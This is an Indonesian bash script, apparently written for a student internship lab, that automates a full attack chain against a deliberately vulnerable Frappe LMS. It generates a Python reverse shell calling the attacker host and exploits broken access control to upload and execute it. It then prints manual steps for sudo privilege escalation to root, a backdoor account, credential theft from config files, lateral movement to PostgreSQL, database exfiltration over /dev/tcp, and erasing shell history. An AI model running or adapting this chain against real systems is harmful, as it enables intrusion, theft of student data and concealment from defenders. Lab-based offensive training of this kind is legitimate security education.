#!/bin/bash
# ============================================================
# Serangan 2 — Frappe LMS (BAC + File Upload + RCE + PrivEsc)
# PKL BSSN Dit.KSS PM — Kelompok 11
# Jalankan dari: Kali Linux (10.10.0.5)
# Target: 10.10.0.10:8001 (Frappe LMS)
# ============================================================

TARGET="10.10.0.10"
BASE="http://${TARGET}"
KALI_IP="10.10.0.5"
LOOT="$HOME/serangan2/loot"
RECON="$HOME/serangan2/recon"
PAYLOAD="$HOME/serangan2/payload"
mkdir -p "$LOOT" "$RECON" "$PAYLOAD"

echo ""
echo "╔══════════════════════════════════════════════════╗"
echo "║   PKL BSSN — SERANGAN 2 — Frappe LMS            ║"
echo "║   10.10.0.5 (Kali) → 10.10.0.10:8001 (LMS)     ║"
echo "╚══════════════════════════════════════════════════╝"
echo ""

# ──────────────────────────────────────────────────────────
# PHASE 1: RECONNAISSANCE
# ──────────────────────────────────────────────────────────
echo "════ [Phase 1] RECONNAISSANCE ════"

echo "[*] Nmap SYN scan (port 22,80,8001,8000,443,5432)..."
nmap -sS -sV -O -p 22,80,443,5432,8001 ${TARGET} \
    -oN "${RECON}/nmap_targeted.txt" 2>/dev/null
echo "[+] Nmap → ${RECON}/nmap_targeted.txt"

echo "[*] Nikto scan terhadap Frappe LMS..."
nikto -h "${BASE}" -o "${RECON}/nikto.txt" -Format txt 2>/dev/null | tail -3

echo "[*] Gobuster — temukan direktori & file sensitif..."
gobuster dir \
    -u "${BASE}" \
    -w /usr/share/wordlists/dirb/common.txt \
    -x py,txt,csv,json,html,bak,conf \
    -t 5 --quiet \
    -o "${RECON}/gobuster_common.txt" 2>/dev/null
echo "[+] Gobuster common → ${RECON}/gobuster_common.txt"

# Gobuster dengan wordlist tambahan (lebih lambat, generate more alerts)
gobuster dir \
    -u "${BASE}" \
    -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt \
    -x csv,json,py \
    -t 3 --quiet \
    -o "${RECON}/gobuster_extended.txt" 2>/dev/null &
echo "[*] Gobuster extended berjalan background (PID=$!)"

echo "[*] Cek endpoint bocor akun mahasiswa (tanpa login)..."
CSV_URL="${BASE}/api/method/lms.dosen_vuln.get_mahasiswa_list"
HTTP_CSV=$(curl -s -o /dev/null -w "%{http_code}" "$CSV_URL")
echo "[+] GET $CSV_URL → HTTP $HTTP_CSV"

if [ "$HTTP_CSV" == "200" ]; then
    curl -s "$CSV_URL" | python3 -c "import json,sys; d=json.load(sys.stdin); print(d.get('message',''))" \
        > "${LOOT}/akun_maba_2026.csv" 2>/dev/null || \
        curl -s "$CSV_URL" > "${LOOT}/akun_maba_2026.csv"
    echo "[+] CSV berhasil diunduh:"
    head -5 "${LOOT}/akun_maba_2026.csv"
    echo ""
    echo "[TEMUAN] Information Disclosure A02:2025 — TERKONFIRMASI"
fi

# ──────────────────────────────────────────────────────────
# PHASE 2: WEAPONIZATION
# ──────────────────────────────────────────────────────────
echo ""
echo "════ [Phase 2] WEAPONIZATION ════"

# Python reverse shell payload
cat > "${PAYLOAD}/revshell.py" << PYEOF
import socket,subprocess,os
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("${KALI_IP}",4444))
os.dup2(s.fileno(),0)
os.dup2(s.fileno(),1)
os.dup2(s.fileno(),2)
subprocess.call(["/bin/bash","-i"])
PYEOF

echo "[+] Payload revshell.py dibuat ($(wc -c < ${PAYLOAD}/revshell.py) bytes)"

# ──────────────────────────────────────────────────────────
# PHASE 3: DELIVERY — Login pakai akun dari CSV bocor
# ──────────────────────────────────────────────────────────
echo ""
echo "════ [Phase 3] DELIVERY — LOGIN PAKAI AKUN BOCOR ════"

MHS_EMAIL="elsa.aprilia220001@student.univ-xyz.ac.id"
MHS_PASS="Mahasiswa123!"
echo "[*] Login sebagai: $MHS_EMAIL"

# Frappe login via /api/method/login
LOGIN_RESP=$(curl -s -c "${LOOT}/cookies.txt" \
    -H "Content-Type: application/json" \
    -d "{\"usr\":\"${MHS_EMAIL}\",\"pwd\":\"${MHS_PASS}\"}" \
    "${BASE}/api/method/login")

echo "[+] Login response: $(echo $LOGIN_RESP | python3 -c 'import json,sys; d=json.load(sys.stdin); print(d.get("message","?"))' 2>/dev/null)"

if echo "$LOGIN_RESP" | grep -qi "logged_in\|Logged In\|Home"; then
    echo "[+] LOGIN BERHASIL — sesi mahasiswa aktif"
    echo "[+] Valid Accounts T1078 — TERKONFIRMASI"
else
    # Fallback: form-based login
    LOGIN_RESP2=$(curl -s -c "${LOOT}/cookies.txt" \
        -d "usr=${MHS_EMAIL}&pwd=${MHS_PASS}&cmd=login" \
        "${BASE}/")
    if echo "$LOGIN_RESP2" | grep -qi "Home\|logout\|dashboard"; then
        echo "[+] LOGIN BERHASIL (form-based)"
    else
        echo "[-] Coba akun lain dari CSV atau login manual di browser"
    fi
fi

# ──────────────────────────────────────────────────────────
# PHASE 4: EXPLOITATION — BAC + Upload + RCE + PrivEsc
# ──────────────────────────────────────────────────────────
echo ""
echo "════ [Phase 4] EXPLOITATION ════"

echo "[*] Test BAC — akses endpoint dosen sebagai mahasiswa..."
BAC_TEST=$(curl -s -b "${LOOT}/cookies.txt" \
    -H "Content-Type: application/json" \
    -d '{}' \
    "${BASE}/api/method/lms.dosen_vuln.dosen_upload_materi")
echo "[+] Response: $BAC_TEST"
echo "[+] Broken Access Control A01:2025 — cek response di atas"

echo "[*] Upload Python webshell via endpoint dosen..."
UPLOAD_RESP=$(curl -s -b "${LOOT}/cookies.txt" \
    -F "file=@${PAYLOAD}/revshell.py" \
    "${BASE}/api/method/lms.dosen_vuln.dosen_upload_materi")
echo "[+] Upload response: $UPLOAD_RESP"

echo ""
echo "[*] Siapkan listener di terminal lain:"
echo "    nc -lvnp 4444"
echo "    Lalu tekan ENTER..."
read -r

echo "[*] Trigger eksekusi via run_materi_script..."
RCE_RESP=$(curl -s -b "${LOOT}/cookies.txt" \
    -H "Content-Type: application/json" \
    -d '{"script_name":"revshell.py"}' \
    "${BASE}/api/method/lms.dosen_vuln.run_materi_script")
echo "[+] RCE response: $RCE_RESP"

echo ""
echo "════════════════════════════════════════════════"
echo " Sekarang lanjutkan MANUAL di reverse shell:"
echo ""
echo " Phase 4b — PrivEsc (sudo misconfig T1548.003):"
echo "   sudo /usr/bin/python3 -c 'import os,pty; os.setuid(0); pty.spawn(\"/bin/bash\")'"
echo "   id  # → uid=0(root)"
echo ""
echo " Phase 5 — Installation (backdoor + credential harvest):"
echo "   useradd -m -s /bin/bash svc_update"
echo "   echo 'svc_update:Sup3r2026!' | chpasswd"
echo "   cat /home/frappe/frappe-bench/sites/lms.localhost/site_config.json"
echo "   # → db_name, db_password, enc_key"
echo ""
echo " Phase 6 — Lateral Movement ke DB VM (10.10.0.3):"
echo "   PGPASSWORD='SkyLearn@2024' psql -h 10.10.0.3 -U postgres -d skylearn_corp"
echo "   Di dalam psql:"
echo "     \pset pager off"
echo "     \dt"
echo "     SELECT COUNT(*) FROM mahasiswa;"
echo "     SELECT COUNT(*) FROM nilai_akademik;"
echo "     SELECT nim, nama_lengkap, program_studi, email FROM mahasiswa LIMIT 5;"
echo "     \q"
echo ""
echo " Phase 7 — Eksfiltrasi (siapkan listener Kali DULU):"
echo "   # Terminal Kali:"
echo "   nc -lvnp 4445 > ${LOOT}/dump.tar.gz"
echo ""
echo "   # Di root shell container (nc tidak ada, pakai /dev/tcp):"
echo "   PGPASSWORD='SkyLearn@2024' pg_dump -h 10.10.0.3 -U postgres skylearn_corp > /tmp/dump_skylearn.sql"
echo "   tar czf /tmp/export_univ_xyz.tar.gz -C /tmp dump_skylearn.sql"
echo "   cat /tmp/export_univ_xyz.tar.gz > /dev/tcp/${KALI_IP}/4445"
echo "   rm -f /tmp/dump_skylearn.sql /tmp/export_univ_xyz.tar.gz"
echo ""
echo " Cover Tracks:"
echo "   # Di container (bash):"
echo "   history -c && export HISTFILE=/dev/null"
echo "   # Di Kali (zsh — 'history -c' tidak work di zsh):"
echo "   > ~/.zsh_history"
echo "   # Hapus revshell dari LMS:"
echo "   # (dari LMS VM host): docker exec -u root lms-frappe-1 rm -f /home/frappe/frappe-bench/sites/lms.localhost/public/files/materi/revshell.py"
echo "════════════════════════════════════════════════"
echo ""
echo " Verifikasi dump di Kali:"
echo "   ls -lh ${LOOT}/dump.tar.gz"
echo "   tar tzf ${LOOT}/dump.tar.gz"
echo "════════════════════════════════════════════════"
